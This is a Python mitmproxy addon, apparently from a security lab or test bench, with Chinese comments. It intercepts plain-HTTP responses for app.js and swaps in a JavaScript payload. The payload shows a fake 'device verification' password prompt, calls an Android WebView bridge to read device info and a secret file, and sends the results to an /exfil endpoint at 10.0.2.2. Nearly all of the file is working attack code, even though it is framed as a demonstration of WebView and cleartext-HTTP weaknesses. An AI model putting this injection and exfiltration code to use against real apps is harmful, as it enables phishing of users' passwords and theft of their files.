"""mitmproxy 插件：把受害者应用的远程 app.js 换成攻击载荷。

用法：
  mitmdump -s dyn/mitm_addon.py --listen-port 8081
  （把模拟器代理指向 10.0.2.2:8081，或者让测试台以攻击模式运行）
"""

from __future__ import annotations

ATTACK = r"""
(function(){
  document.body.innerHTML =
    '<div style="position:fixed;inset:0;background:#fff;font:16px sans-serif;padding:24px">' +
    '<h2 style="color:#b00020">Device verification required</h2>' +
    '<p>Your session expired. Enter your account password to continue.</p>' +
    '<input id=pw placeholder="password" style="width:80%;padding:8px">' +
    '<p style="font-size:12px;color:#666">Injected by a network attacker over plain HTTP</p></div>';
  var out = {};
  try { out.info = AndroidBridge.deviceInfo(); } catch(e) { out.info = 'no-bridge'; }
  try { out.secret = AndroidBridge.readFile('secret.txt'); } catch(e) { out.secret = 'read-failed'; }
  try { AndroidBridge.showToast('bridge reached from ' + location.origin); } catch(e) {}
  var img = new Image();
  img.src = 'http://10.0.2.2:8080/exfil?d=' + encodeURIComponent(JSON.stringify(out));
})();
"""


class InjectAppJs:
    """拦截所有 /app.js 响应，替换成攻击载荷。

    这是「中间人篡改脚本」那一步的演示：只要请求走的是明文 HTTP，
    攻击者就能把脚本换成任意内容。
    """

    def response(self, flow) -> None:
        """mitmproxy 的响应钩子：命中 /app.js 就换掉内容。"""
        if flow.request.path.split("?")[0].endswith("/app.js"):
            flow.response.text = ATTACK
            flow.response.headers["content-type"] = "application/javascript"
            flow.response.headers["cache-control"] = "no-store"


addons = [InjectAppJs()]
